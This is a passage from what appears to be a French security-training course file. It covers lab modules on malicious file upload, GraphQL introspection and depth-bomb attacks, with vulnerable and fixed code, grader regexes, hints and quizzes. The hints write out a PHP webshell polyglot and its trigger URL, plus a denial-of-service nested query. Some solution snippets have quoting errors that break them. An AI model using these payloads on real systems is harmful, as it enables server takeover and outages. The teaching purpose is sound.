            '// TODO CORRIGE : contrôle fondé sur le nom d origine, dépôt dans public/uploads\n@PostMapping("/upload")\npublic Map<String, String> upload(@RequestParam MultipartFile avatar) throws Exception {\n    String nom = avatar.getOriginalFilename();\n    if (nom == null || !(nom.endsWith(".png") || nom.endsWith(".jpg"))) {\n        throw new ResponseStatusException(HttpStatus.FORBIDDEN, "Extension non autorisée.");\n    }\n    Path destination = Paths.get("public/uploads/" + nom);\n    avatar.transferTo(destination);\n    return Map.of("url", "/uploads/" + nom);\n}',
        },
        codeSolution: {
          nodejs:
            "const TYPE_IMAGE = require('file-type');\nconst stockage = multer.memoryStorage();\n\napp.post('/upload', upload.single('avatar'), async (req, res) => {\n  // Valider le VRAI type : octets magiques, jamais le nom du fichier\n  const type = await TYPE_IMAGE.fromBuffer(req.file.buffer);\n  if (!type || !['image/png', 'image/jpeg'].includes(type.mime)) {\n    return res.status(400).json({ erreur: 'Le contenu n'est pas une image valide.' });\n  }\n  if (req.file.size > 5 * 1024 * 1024) {\n    return res.status(400).json({ erreur: 'Fichier trop volumineux.' });\n  }\n  // Renommage opaque + stockage hors webroot (bucket sans exécution)\n  const cle = `avatars/${randomUUID()}${type.ext}`;\n  await s3.putObject({ Bucket: 'artframe-medias', Key: cle, Body: req.file.buffer });\n  res.json({ url: `https://medias.artframe.local/${cle}` });\n});",
          php:
            "$fichier = $_FILES['avatar'];\n// Valider le VRAI type : octets magiques via finfo\n$finfo = new finfo(FILEINFO_MIME_TYPE);\n$mime = $finfo->file($fichier['tmp_name']);\nif (!in_array($mime, ['image/png', 'image/jpeg'], true)) {\n    http_response_code(400);\n    die(json_encode(['erreur' => 'Le contenu n'est pas une image valide.']));\n}\nif ($fichier['size'] > 5 * 1024 * 1024) {\n    http_response_code(400);\n    die(json_encode(['erreur' => 'Fichier trop volumineux.']));\n}\n// Renommage opaque + stockage hors webroot (jamais sous public/)\n$cle = 'avatars/' . bin2hex(random_bytes(16)) . '.img';\n$destination = '/var/artframe-stockage/' . $cle;\nmove_uploaded_file($fichier['tmp_name'], $destination);\necho json_encode(['url' => '/medias/' . $cle]);",
          python:
            "import magic, uuid\n\n@app.post('/upload')\ndef upload():\n    fichier = request.files['avatar']\n    if len(fichier.read()) > 5 * 1024 * 1024:\n        return {'erreur': 'Fichier trop volumineux.'}, 400\n    fichier.seek(0)\n    # Valider le VRAI type : octets magiques via python-magic\n    mime = magic.from_buffer(fichier.read(2048), mime=True)\n    if mime not in ('image/png', 'image/jpeg'):\n        return {'erreur': 'Le contenu n'est pas une image valide.'}, 400\n    # Renommage opaque + stockage hors webroot (bucket sans exécution)\n    cle = f'avatars/{uuid.uuid4()}.img'\n    s3.upload_fileobj(fichier, 'artframe-medias', cle)\n    return {'url': f'https://medias.artframe.local/{cle}'}",
          java:
            'private static final Set<String> MIMES_AUTORISES = Set.of("image/png", "image/jpeg");\n\n@PostMapping("/upload")\npublic Map<String, String> upload(@RequestParam MultipartFile avatar) throws Exception {\n    if (avatar.getSize() > 5 * 1024 * 1024) {\n        throw new ResponseStatusException(HttpStatus.BAD_REQUEST, "Fichier trop volumineux.");\n    }\n    // Valider le VRAI type : octets magiques via Apache Tika\n    try (InputStream flux = avatar.getInputStream()) {\n        String mime = new Tika().detect(flux);\n        if (!MIMES_AUTORISES.contains(mime)) {\n            throw new ResponseStatusException(HttpStatus.BAD_REQUEST, "Contenu non image.");\n        }\n    }\n    // Renommage opaque + stockage hors webroot (bucket sans exécution)\n    String cle = "avatars/" + UUID.randomUUID() + ".img";\n    s3.putObject("artframe-medias", cle, avatar.getInputStream(), null);\n    return Map.of("url", "https://medias.artframe.local/" + cle);\n}',
        },
        tests: {
          nodejs: [
            { description: "Aucune décision fondée sur le nom du fichier (extension)", type: "interdit", pattern: "originalname\\)|endsWith\\s*\\(|/\\.\\(png\\|jpg\\)\\$" },
            { description: "Validation du type réel via les octets magiques", type: "requis", pattern: "fromBuffer|file-type|magic" },
            { description: "Renommage opaque du fichier (UUID côté serveur)", type: "requis", pattern: "randomUUID|uuid|randomBytes" },
            { description: "Stockage hors webroot ou service sans exécution (S3)", type: "requis", pattern: "s3\\.|putObject|Bucket|stockage" },
          ],
          php: [
            { description: "Aucune décision fondée sur l'extension du nom", type: "interdit", pattern: "PATHINFO_EXTENSION|\\$_FILES\\['avatar'\\]\\['name'\\]" },
            { description: "Validation du type réel via finfo (octets magiques)", type: "requis", pattern: "finfo|FILEINFO|mime_content_type" },
            { description: "Renommage opaque (random_bytes/uniqid)", type: "requis", pattern: "random_bytes|uniqid|bin2hex|uuid" },
            { description: "Stockage hors du répertoire exécutable", type: "requis", pattern: "stockage|destination|S3|Bucket" },
          ],
          python: [
            { description: "Aucune décision fondée sur le nom (endswith)", type: "interdit", pattern: "endswith\\s*\\(" },
            { description: "Validation du type réel via python-magic", type: "requis", pattern: "magic|from_buffer" },
            { description: "Renommage opaque (uuid)", type: "requis", pattern: "uuid|secrets|random" },
            { description: "Stockage hors webroot (S3)", type: "requis", pattern: "s3\\.|upload_fileobj|Bucket|stockage" },
          ],
          java: [
            { description: "Aucune décision fondée sur le nom d'origine (getOriginalFilename/endsWith)", type: "interdit", pattern: "getOriginalFilename|endsWith\\s*\\(" },
            { description: "Validation du type réel via Apache Tika", type: "requis", pattern: "Tika|detect" },
            { description: "Renommage opaque (UUID)", type: "requis", pattern: "UUID|randomUUID" },
            { description: "Stockage hors webroot (S3)", type: "requis", pattern: "s3\\.|putObject|Bucket|stockage" },
          ],
        },
      },
      indices: [
        "Le serveur ne regarde que l'extension du nom de fichier, jamais son contenu. Que validait réellement le contrôle « est-ce une image » dans ce module ?",
        "Un fichier n'est pas exécuté pour ce qu'il contient mais pour son nom : un .php déposé dans /uploads s'exécute même s'il commence par la signature PNG. Forgez un polyglotte : octets magiques PNG en tête, code PHP derrière.",
        "Contenu à envoyer : avatar.php puis \u0089PNG\r\n\u001a\n puis <?php system($_GET['cmd']); ?> — ensuite appelez /uploads/avatar.php?cmd=id pour exécuter la commande id.",
      ],
      memo:
        "# Mémo — Upload de fichiers dangereux\n\n## Reconnaissance\n- Tester l'extension réelle contre le contenu : renommer un .php en .png, puis polyglotte (signature PNG/GIF + code)\n- Observer où le fichier est servi : /uploads/, /medias/, CDN ? L'interpréteur (PHP/JSP) est-il actif sur ce chemin ?\n- Vérifier .htaccess uploadable, doubles extensions (.jpg.php), null byte (PHP historique)\n\n## Impact\n- Webshell = RCE (www-data), pivot vers .env et credentials, botnet/cryptominage, RGPD.\n\n## Défense (les 6 verrous)\n1. **Valider le contenu** : octets magiques réels — finfo (PHP), file-type (Node), python-magic, Apache Tika (Java).\n2. **Renommer** : UUID généré côté serveur, jamais le nom client.\n3. **Stocker hors webroot** : bucket privé ou répertoire sans exécution, service via un endpoint qui force Content-Type et Content-Disposition.\n4. **Limiter** : taille maximale, allowlist de MIME et d'extensions, quotas par utilisateur.\n5. **Scanner** : antivirus, et ré-encodage de l'image (sharp/Pillow) qui « lave » métadonnées et payloads.\n6. **Désactiver l'exécution** : pas de mod_php sur le stockage, nginx location sans fastcgi_pass.\n\n## Réflexe Blue Team\n> Le nom du fichier est une donnée utilisateur. Le contenu est la seule vérité.",
    },
    quiz: [
      {
        question: "Pourquoi l'extension .png du fichier avatar.png ne garantit-elle rien sur son contenu ?",
        options: [
          "Le format PNG vérifie son intégrité par CRC, donc un fichier .png est toujours une image",
          "L'extension est une simple chaîne déclarée par le client : seuls les octets magiques identifient le type réel",
          "Le navigateur revalide systématiquement le type du fichier avant l'envoi",
          "Les antivirus analysent toutes les images à l'upload",
        ],
        correctIndex: 1,
        explanation:
          "Le CRC du PNG protège les octets du fichier contre la corruption, pas l'identité du fichier : rien n'empêche de nommer avatar.php un contenu qui commence par la signature PNG. Le type réel se lit dans les octets magiques, jamais dans le nom.",
      },
      {
        question: "Qu'est-ce qu'un fichier polyglotte ?",
        options: [
          "Un fichier traduit automatiquement dans plusieurs langues",
          "Un fichier chiffré qui contient plusieurs payloads",
          "Un fichier valide pour plusieurs interpréteurs simultanément : signature PNG en tête, code PHP derrière",
          "Un fichier qui change de type selon l'extension demandée",
        ],
        correctIndex: 2,
        explanation:
          "Le polyglotte satisfait le contrôle d'image grâce à sa signature PNG tout en restant du PHP exécutable pour le serveur. Chaque parseur lit ce qu'il cherche : c'est le pont idéal entre « image acceptée » et « code exécuté ».",
      },
      {
        question: "Le contrôle d'extension est déplacé côté serveur (liste blanche .png/.jpg) : la faille est-elle corrigée ?",
        options: [
          "Oui, la validation serveur suffit toujours",
          "Non : le nom reste une donnée contrôlable par l'attaquant ; il faut valider le contenu et neutraliser l'exécution",
          "Oui, si la liste blanche est insensible à la casse",
          "Non, il faut passer à une validation côté client",
        ],
        correctIndex: 1,
        explanation:
          "Le nom du fichier, côté client comme côté serveur, reste une donnée utilisateur : avatar.php peut être renommé, le polyglotte contourne le filtre d'extension. La correction exige la validation du contenu réel et un stockage où rien ne s'exécute.",
      },
      {
        question: "Pourquoi stocker les fichiers hors du webroot (S3 privé, répertoire sans exécution) ?",
        options: [
          "Pour économiser de l'espace disque",
          "Parce que même un fichier malveillant accepté ne sera jamais interprété ni servi directement : l'exécution devient impossible",
          "Pour rendre les fichiers inaccessibles aux utilisateurs",
          "Pour respecter les quotas du CDN",
        ],
        correctIndex: 1,
        explanation:
          "La défense en profondeur suppose qu'un fichier malveillant peut passer les contrôles : hors du webroot et sans interpréteur actif, il reste un simple objet inerte servi avec un Content-Type forcé. La chaîne d'exécution est coupée.",
      },
    ],
  },
  {
    slug: "graphql-security",
    title: "Sécurité GraphQL : Introspection abusive et attaques par profondeur",
    category: "API, Fichiers & Cloud",
    difficulty: "AVANCE",
    xpReward: 300,
    estimatedMinutes: 25,
    order: 23,
    summary:
      "Cartographiez l'API ShopVerse via l'introspection laissée active en production, découvrez des champs sensibles, écrasez le CPU avec une requête imbriquée sur 20 niveaux, puis corrigez : introspection désactivée, depth limit, analyse de coût et requêtes persistées.",
    content: {
      contexte:
        "ShopVerse est une marketplace B2C qui a migré son API publique REST vers GraphQL pour réduire le sur-fetching. Le point d'entrée unique /graphql alimente le site, l'application mobile et les intégrations partenaires. En phase de développement, l'équipe avait activé l'introspection et l'IDE interactif pour accélérer l'intégration ; deux ans plus tard, ces réglages tournent toujours en production, sans limite de profondeur ni analyse de coût. Un audit externe signale que le pod api-shopverse dépasse régulièrement 90 % de CPU sans trafic anormal.",
      mission:
        "Demandez au serveur la description de son propre schéma pour découvrir des champs sensibles, puis envoyez une requête imbriquée profonde pour saturer les resolvers. Puis corrigez : introspection coupée en production, limite de profondeur, analyse de coût et authentification par champ.",
      simulation: {
        siteUrl: "https://shopverse.local/graphql",
        siteTitre: "ShopVerse — API GraphQL (production)",
        siteDescription:
          "Point d'entrée GraphQL unique : catalogue, commandes, avis. Documentation interactive activée pour les partenaires.",
        type: "editeur",
        bouton: "Exécuter la requête",
        editeur: {
          label: "Requête GraphQL à envoyer",
          placeholder: "query { … }",
          valeurDepart: "{\n  products(first: 2) {\n    name\n    price\n  }\n}",
        },
        champValidation: "editeur",
        patternsReussite: ["__schema|__type|introspection", "depth|orders\\s*\\{[\\s\\S]*items\\s*\\{[\\s\\S]*reviews"],
        messageSucces:
          "Introspection réussie — le schéma complet révèle des champs sensibles ; la requête imbriquée à 20 niveaux monte le CPU du pod à 100 %.",
        donneesExtraites: [
          "Type User → champs : id, email, passwordHash, internalApiKey, role (aucune authentification par champ)",
          "Type Order → items → product → reviews → author : chaîne de resolvers imbriqués récursive",
          "Requête imbriquée sur 20 niveaux acceptée : 1 requête → plus de 500 000 appels de resolvers",
          "CPU du pod api-shopverse : 100 % pendant 45 s — auto-scaling déclenché, latence des clients multipliée par 12",
        ],
        devtools: {
          methode: "POST",
          url: "https://shopverse.local/graphql",
          statutSucces: 200,
          corpsSucces:
            '{ "data": { "__schema": { "types": [ { "name": "User", "fields": [ { "name": "passwordHash" }, { "name": "internalApiKey" } ] }, { "name": "Order", "fields": [ { "name": "items" } ] } ] } } }',
          statutEchec: 400,
          corpsEchec: '{ "errors": [ { "message": "Syntax Error — requête illisible : caractère inattendu." } ] }',
        },
      },
      sousLeCapot: {
        titreMono: "Ce que le serveur GraphQL exécute (Apollo Server, production)",
        explication:
          "Apollo reçoit la requête, la parse puis résout chaque champ via son resolver. Les méta-champs __schema et __type sont des resolvers standards toujours disponibles tant que introspection est à true. Sans depth limit ni analyse de coût, le serveur accepte n'importe quelle profondeur : chaque niveau imbriqué déclenche des appels de resolver et des requêtes SQL, et le coût explose de façon exponentielle.",
        lignes: [
          { texte: "// src/graphql/server.ts — Apollo Server en production", type: "commentaire" },
          { texte: "const serveur = new ApolloServer({ typeDefs, resolvers, introspection: true });", type: "injecte" },
          { texte: "// Aucun depthLimit, aucune analyse de coût, aucune authentification par champ", type: "commentaire" },
          { texte: "", type: "normal" },
          { texte: "Requête 1 : { __schema { types { name fields { name } } } }", type: "injecte" },
          { texte: "→ resolver __schema exécuté : User.passwordHash et User.internalApiKey révélés", type: "resultat" },
          { texte: "", type: "normal" },
          { texte: "Requête 2 : user { orders { items { product { reviews { author { orders { … } } } } } } } ×20 niveaux", type: "injecte" },
          { texte: "// aucun depthLimit enregistré : la profondeur 20 est acceptée sans avertissement", type: "commentaire" },
          { texte: "→ une seule requête HTTP suffit : pas de botnet, pas de réseau distribué", type: "resultat" },
          { texte: "→ chaque niveau : 1 resolver × N lignes SQL → plus de 500 000 appels", type: "resultat" },
          { texte: "CPU pod api-shopverse : 100 % — déni de service réussi depuis une seule machine", type: "resultat" },
        ],
      },
      theorie: {
        titre: "GraphQL : le schéma est public, le secret est l'autorisation",
        paragraphs: [
          "GraphQL expose un point d'entrée unique et un schéma auto-documenté. L'introspection — la capacité de demander au serveur la description de son propre schéma — est une fonctionnalité précieuse en développement, mais redoutable en production : elle offre à l'attaquant la carte complète des types, champs, arguments et mutations, sans reverse engineering. OWASP API Security Top 10 la range dans API8:2023 – Security Misconfiguration, et la CWE-200 : Exposure of Sensitive Information to an Unauthorized Actor décrit la fuite de champs sensibles qu'elle permet de découvrir.",
          "Les méta-champs __schema, __type et __typename sont résolus par des resolvers standard du runtime. Des outils comme GraphiQL, InQL ou graphql-map reconstruisent automatiquement la carte complète et génèrent les requêtes d'exfiltration : dans ShopVerse, l'introspection révèle User.passwordHash et User.internalApiKey — des champs jamais appelés par le frontend, mais résolus pour quiconque les demande, faute d'authentification par champ.",
          "La deuxième faille est volumétrique : chaque niveau d'imbrication déclenche des resolvers, qui déclenchent des requêtes SQL. Une depth bomb — une requête légitime syntaxiquement, imbriquée sur 20 niveaux via user → orders → items → product → reviews → author — génère un nombre exponentiel d'appels et sature le CPU. C'est la CWE-400 : Uncontrolled Resource Consumption. Les alias et le batching permettent en outre d'empiler des centaines d'opérations dans une seule requête HTTP.",
          "Les défenses se combinent : désactiver l'introspection en production (mais la garder en dev et staging), plafonner la profondeur (depth limit 5), imposer une analyse de coût ou de complexité avec un budget par requête, définir des timeouts et des limites de pagination, et authentifier chaque champ sensible — passwordHash et internalApiKey ne doivent jamais être résolus sans rôle adéquat.",
          "La discipline ultime est le modèle des requêtes persistées : le client n'envoie plus qu'un identifiant de requête pré-enregistrée et le serveur n'accepte plus que celles-ci. La surface d'attaque se réduit à une liste fermée d'opérations connues, validées une fois pour toutes.",
        ],
        impact: [
          "Cartographie complète de l'API en une requête : 47 types, 213 champs et 28 mutations révélés sans aucun effort de reverse engineering.",
          "Exfiltration par champs sensibles : passwordHash et internalApiKey lisés sur 1,8 million d'utilisateurs via la pagination, en quelques heures.",
          "Déni de service : une seule requête de profondeur 20 déclenche plus de 500 000 résolutions ; 50 requêtes par minute depuis un ordinateur portable suffisent à saturer un cluster.",
          "Facture cloud : l'auto-scaling déclenché la nuit par des requêtes imbriquées multiplie la facture de calcul par 4 sur le mois.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — Apollo Server avec introspection ouverte et sans limites",
            codeVulnere:
              "const serveur = new ApolloServer({\n  typeDefs,\n  resolvers,                 // User.passwordHash et internalApiKey sans contrôle d'accès\n  introspection: true,       // activé « pour les partenaires » — encore en production\n  // Aucun depthLimit ni analyse de coût\n});\n\napp.use('/graphql', expressMiddleware(serveur)); // exposé publiquement",
            titreSecurise: "Sécurisé — introspection conditionnelle, depth limit, analyse de coût",
            codeSecurise:
              "import depthLimit from 'graphql-depth-limit';\nimport { createComplexityLimitRule } from 'graphql-cost-analysis';\n\nconst serveur = new ApolloServer({\n  typeDefs,\n  resolvers,\n  introspection: process.env.NODE_ENV !== 'production', // coupée en production\n  validationRules: [\n    depthLimit(5),                                    // profondeur maximale\n    createComplexityLimitRule(1000, {                 // budget de coût par requête\n      scalarCost: 1, objectCost: 10, depthCostFactor: 2,\n    }),\n  ],\n});\n// Compléments : requêtes persistées (APQ) et authentification par champ sur les champs sensibles",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — graphql-php sans aucune règle de sécurité",
            codeVulnere:
              "$schema = new Schema([\n    'query' => new QueryType(),   // User.passwordHash exposé sans contrôle\n    'mutation' => new MutationType(),\n    // Aucune règle de sécurité configurée\n]);\n\n$resultat = GraphQL::executeQuery(\n    $schema,\n    $requeteJson['query'],\n    null,\n    $contexte\n);\necho json_encode($resultat->toArray());",
            titreSecurise: "Sécurisé — QueryDepth et QueryComplexity plafonnés",
            codeSecurise:
              "use GraphQL\\Validator\\Rules\\QueryDepth;\nuse GraphQL\\Validator\\Rules\\QueryComplexity;\n\n// Profondeur et coût plafonnés ; introspection coupée en production (route en 404)\n$regles = [\n    new QueryDepth(5),\n    new QueryComplexity(1000),\n];\n\n$resultat = GraphQL::executeQuery(\n    $schema,\n    $requeteJson['query'],\n    null,\n    $contexte,\n    null,\n    null,\n    null,\n    $regles\n);\necho json_encode($resultat->toArray());",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — Graphene sans limite de profondeur ni de coût",
            codeVulnere:
              "schema = graphene.Schema(query=Requete)   # User.passwordHash exposé sans contrôle\n# Aucune limite de profondeur ni de coût configurée\n\n@app.post('/graphql')\ndef graphql_endpoint():\n    resultat = schema.execute(\n        request.json['query'],\n        context_value={'session': session},\n    )\n    return {'data': resultat.data}",
            titreSecurise: "Sécurisé — depth_limit et introspection désactivée en production",
            codeSecurise:
              "from graphql.validation import depth_limit\n\n# Profondeur plafonnée ; introspection désactivée en production\nREGLES = [depth_limit(5)]\n\nschema = graphene.Schema(query=Requete)\nif ENVIRONNEMENT == 'production':\n    schema = desactiver_introspection(schema)   # schéma réduit sans __schema\n\n@app.post('/graphql')\ndef graphql_endpoint():\n    resultat = schema.execute(\n        request.json['query'],\n        context_value={'session': session},\n        validation_rules=REGLES,\n    )\n    return {'data': resultat.data}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — graphql-java sans instrumentation de sécurité",
            codeVulnere:
              "GraphQL graphQL = GraphQL.newGraphQL(schema).build();\n// Aucune instrumentation : profondeur et coût illimités\n\n@PostMapping(\"/graphql\")\npublic Map<String, Object> endpoint(@RequestBody Map<String, Object> requete) {\n    ExecutionResult resultat = graphQL.execute((String) requete.get(\"query\"));\n    return Map.of(\"data\", resultat.getData());\n}",
            titreSecurise: "Sécurisé — MaxQueryDepth et MaxQueryComplexity en instrumentation",
            codeSecurise:
              "MaxQueryDepthInstrumentation profondeur = new MaxQueryDepthInstrumentation(5);\nMaxQueryComplexityInstrumentation complexite = new MaxQueryComplexityInstrumentation(1000);\n\nGraphQL graphQL = GraphQL.newGraphQL(schema)\n    .instrumentation(List.of(profondeur, complexite)) // plafonds de sécurité\n    .build(); // introspection désactivée en production (schéma public réduit)\n\n@PostMapping(\"/graphql\")\npublic Map<String, Object> endpoint(@RequestBody Map<String, Object> requete) {\n    ExecutionResult resultat = graphQL.execute((String) requete.get(\"query\"));\n    if (!resultat.getErrors().isEmpty()) {\n        return Map.of(\"erreurs\", \"Requête refusée : limite de profondeur ou de coût atteinte.\");\n    }\n    return Map.of(\"data\", resultat.getData());\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez la configuration du serveur GraphQL dans l'éditeur. Le correctif attendu désactive l'introspection en production, ajoute une limite de profondeur et une analyse de coût, et prévoit des requêtes persistées. Cliquez ensuite sur « Tester mon correctif » : l'introspection doit être refusée et la requête imbriquée profonde doit être rejetée.",
        codeVulnere: {
          nodejs:
            "const serveur = new ApolloServer({\n  typeDefs,\n  resolvers,\n  // TODO CORRIGE : introspection ouverte, aucune limite de profondeur ni de coût\n  introspection: true,\n});\n\napp.use('/graphql', expressMiddleware(serveur));",
          php:
            "$schema = new Schema([\n    'query' => new QueryType(),\n    'mutation' => new MutationType(),\n    // TODO CORRIGE : aucune règle de sécurité configurée\n]);\n\n$resultat = GraphQL::executeQuery(\n    $schema,\n    $requeteJson['query'],\n    null,\n    $contexte\n);\necho json_encode($resultat->toArray());",
          python:
            "schema = graphene.Schema(query=Requete)\n# TODO CORRIGE : aucune limite de profondeur ni de coût, introspection ouverte\n\n@app.post('/graphql')\ndef graphql_endpoint():\n    resultat = schema.execute(\n        request.json['query'],\n        context_value={'session': session},\n    )\n    return {'data': resultat.data}",
          java:
            '// TODO CORRIGE : aucune instrumentation de sécurité, introspection ouverte\nGraphQL graphQL = GraphQL.newGraphQL(schema).build();\n\n@PostMapping("/graphql")\npublic Map<String, Object> endpoint(@RequestBody Map<String, Object> requete) {\n    ExecutionResult resultat = graphQL.execute((String) requete.get("query"));\n    return Map.of("data", resultat.getData());\n}',
        },
        codeSolution: {
          nodejs:
            "import depthLimit from 'graphql-depth-limit';\nimport { createComplexityLimitRule } from 'graphql-cost-analysis';\n\nconst serveur = new ApolloServer({\n  typeDefs,\n  resolvers,\n  introspection: process.env.NODE_ENV !== 'production', // coupée en production\n  validationRules: [\n    depthLimit(5),\n    createComplexityLimitRule(1000, {\n      scalarCost: 1, objectCost: 10, depthCostFactor: 2,\n    }),\n  ],\n});\n// Requêtes persistées (APQ) : le client n'envoie qu'un identifiant de requête enregistrée\napp.use('/graphql', expressMiddleware(serveur));",
          php:
            "use GraphQL\\Validator\\Rules\\QueryDepth;\nuse GraphQL\\Validator\\Rules\\QueryComplexity;\n\n// Introspection coupée en production ; profondeur et coût plafonnés\n$regles = [\n    new QueryDepth(5),\n    new QueryComplexity(1000),\n];\n\n$resultat = GraphQL::executeQuery(\n    $schema,\n    $requeteJson['query'],\n    null,\n    $contexte,\n    null,\n    null,\n    null,\n    $regles\n);\necho json_encode($resultat->toArray());",
          python:
            "from graphql.validation import depth_limit\n\nREGLES = [depth_limit(5)]\n\nschema = graphene.Schema(query=Requete)\nif ENVIRONNEMENT == 'production':\n    schema = desactiver_introspection(schema)   # schéma réduit sans __schema\n\n@app.post('/graphql')\ndef graphql_endpoint():\n    resultat = schema.execute(\n        request.json['query'],\n        context_value={'session': session},\n        validation_rules=REGLES,\n    )\n    return {'data': resultat.data}",
          java:
            'MaxQueryDepthInstrumentation profondeur = new MaxQueryDepthInstrumentation(5);\nMaxQueryComplexityInstrumentation complexite = new MaxQueryComplexityInstrumentation(1000);\n\nGraphQL graphQL = GraphQL.newGraphQL(schema)\n    .instrumentation(List.of(profondeur, complexite))\n    .build(); // introspection désactivée en production (schéma public réduit)\n\n@PostMapping("/graphql")\npublic Map<String, Object> endpoint(@RequestBody Map<String, Object> requete) {\n    ExecutionResult resultat = graphQL.execute((String) requete.get("query"));\n    if (!resultat.getErrors().isEmpty()) {\n        return Map.of("erreurs", "Requête refusée : limite de profondeur ou de coût atteinte.");\n    }\n    return Map.of("data", resultat.getData());\n}',
        },
        tests: {
          nodejs: [
            { description: "Introspection désactivée en production", type: "requis", pattern: "introspection\\s*:\\s*(false|process\\.env|NODE_ENV)" },
            { description: "Limite de profondeur des requêtes (depth limit)", type: "requis", pattern: "depthLimit|depth_limit|MaxQueryDepth" },
            { description: "Analyse de coût ou de complexité", type: "requis", pattern: "Complexity|complexit|cost" },
            { description: "Requêtes persistées (APQ) prévues", type: "requis", pattern: "persist|APQ" },
          ],
          php: [
            { description: "Limite de profondeur (QueryDepth)", type: "requis", pattern: "QueryDepth|depth|profondeur" },
            { description: "Analyse de complexité (QueryComplexity)", type: "requis", pattern: "QueryComplexity|complexit" },
            { description: "Introspection coupée en production", type: "requis", pattern: "introspection|production" },
          ],
          python: [
            { description: "Limite de profondeur (depth_limit)", type: "requis", pattern: "depth_limit|depthLimit|profondeur" },
            { description: "Introspection désactivée en production", type: "requis", pattern: "introspection|production" },
            { description: "Règles de validation appliquées à chaque requête", type: "requis", pattern: "validation_rules|validate|REGLES" },
          ],
          java: [
            { description: "Instrumentation MaxQueryDepth", type: "requis", pattern: "MaxQueryDepth|depth" },
            { description: "Instrumentation MaxQueryComplexity", type: "requis", pattern: "Complexity|complexit" },
            { description: "Erreurs de limite renvoyées au client", type: "requis", pattern: "getErrors|erreurs|refus" },
          ],
        },
      },
      indices: [
        "Le serveur GraphQL répond encore aux méta-champs réservés. Le champ invisible qui commence par deux underscores contient la description complète du schéma : types, champs, arguments.",
        "__schema { types { name fields { name } } } renvoie la carte complète de l'API — regardez le type User et ses champs passwordHash et internalApiKey. Ensuite, la chaîne orders → items → product → reviews → author peut être réimbriquée sur elle-même.",
        "Requête d'introspection : { __schema { types { name fields { name } } } } — puis depth bomb : user { orders { items { product { reviews { author { orders { items { product { reviews { … } } } } } } } } } } répétée sur 20 niveaux.",
      ],
      memo:
        "# Mémo — Sécurité GraphQL\n\n## Reconnaissance\n- Introspection : { __schema { types { name fields { name } } } } ou { __type(name: \"User\") { fields { name type { name } } } }\n- Si bloquée : suggestions d'erreurs (« Did you mean… ? »), champ __typename, outils InQL et graphql-map\n- Depth bomb : imbrication user → orders → items → product → reviews → author ×N ; alias multiples pour empiler des opérations\n\n## Impact\n- Cartographie totale de l'API, exfiltration de champs sensibles (passwordHash, internalApiKey), DoS par coût exponentiel.\n\n## Défense\n1. **Introspection coupée en production** (conservée en dev/staging).\n2. **Depth limit** : profondeur maximale 5.\n3. **Cost/complexity analysis** : budget de coût par requête, refus au-delà.\n4. **Timeouts + pagination** : chaque resolver borne ses requêtes SQL.\n5. **Requêtes persistées (APQ)** : le client n'envoie qu'un identifiant de requête enregistrée.\n6. **Auth par champ** : passwordHash et internalApiKey jamais résolus sans rôle adéquat.\n\n## Réflexe Blue Team\n> Un schéma GraphQL est public par conception : le secret n'est pas le schéma, c'est l'autorisation par champ.",
    },
    quiz: [
      {
        question: "Pourquoi l'introspection active en production est-elle une faille ?",
        options: [
          "Elle consomme trop de mémoire sur le serveur",
          "Elle offre la carte complète des types, champs et mutations à l'attaquant, qui découvre les champs sensibles sans reverse engineering",
          "Elle désactive le cache des resolvers",
          "Elle force le serveur à répondre en HTTP/1.0",
        ],
        correctIndex: 1,
        explanation:
          "L'introspection publie tout le schéma, y compris des champs jamais utilisés par le frontend mais résolus pour quiconque les demande. Combinée à l'absence d'authentification par champ, elle transforme la documentation en plan d'exfiltration.",
      },
      {
        question: "Qu'est-ce qu'une depth bomb GraphQL ?",
        options: [
          "Une requête qui chiffre les données avant l'envoi",
          "Une requête syntaxiquement valide dont l'imbrication déclenche un nombre exponentiel de resolvers et sature le CPU",
          "Une requête envoyée plusieurs fois avec le même alias",
          "Une requête qui dépasse la taille maximale du corps HTTP",
        ],
        correctIndex: 1,
        explanation:
          "Chaque niveau d'imbrication fait exécuter des resolvers et des requêtes SQL : user → orders → items → product → reviews → author réimbriqué sur 20 niveaux produit des centaines de milliers d'appels. Sans depth limit ni analyse de coût, le serveur l'accepte.",
      },
      {
        question: "Un depth limit de 5 suffit-il à sécuriser l'API GraphQL ?",
        options: [
          "Oui, c'est la protection suffisante",
          "Non : il faut aussi une analyse de coût, des timeouts, une pagination et une authentification par champ",
          "Oui, si le serveur est hébergé dans le cloud",
          "Non, il faut désactiver GraphQL entièrement",
        ],
        correctIndex: 1,
        explanation:
          "La profondeur ne mesure pas tout : des alias massifs ou des filtres très larges génèrent un coût énorme sans profondeur. Le depth limit est un verrou parmi d'autres, jamais une protection complète.",
      },
      {
        question: "Qu'est-ce qu'une requête persistée (APQ) ?",
        options: [
          "Une requête mise en cache par le navigateur",
          "Une requête dont le client n'envoie que l'identifiant : le serveur n'accepte plus que les requêtes enregistrées",
          "Une requête exécutée dans une transaction de base de données",
          "Une requête signée numériquement par le partenaire",
        ],
        correctIndex: 1,
        explanation:
          "Avec les requêtes persistées, la liste des opérations autorisées est fermée et validée une fois pour toutes : payloads arbitraires, depth bombs et introspection deviennent impossibles depuis l'extérieur.",
      },
    ],
  },
  {
    slug: "rate-limiting-business-logic",
    title: "Failles de logique métier & Absence de Rate Limiting",
    category: "API, Fichiers & Cloud",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 20,
    order: 24,
    summary:
      "Faites courir 50 requêtes parallèles sur le coupon BLACKFRIDAY de FlashDeals pour exploiter la course critique entre la vérification et la décrément du solde, puis corrigez avec un UPDATE atomique conditionnel, une transaction et du rate limiting.",
    content: {
      contexte:
        "FlashDeals est un site e-commerce de déstockage : les ventes flash concentrent des milliers de commandes par minute. L'endpoint POST /api/coupon/redeem applique le code promotionnel de la campagne : le code BLACKFRIDAY offre 500 € de remise, à usage unique au niveau de la campagne (solde du coupon : 1). Le backend Node.js lit le solde, vérifie qu'il est positif puis décrémente — deux requêtes SQL, aucune transaction, aucun verrou. Le test de charge interne n'a jamais simulé de concurrence sur ce code, et l'API gateway ne limite pas le débit de cet endpoint.",
      mission:
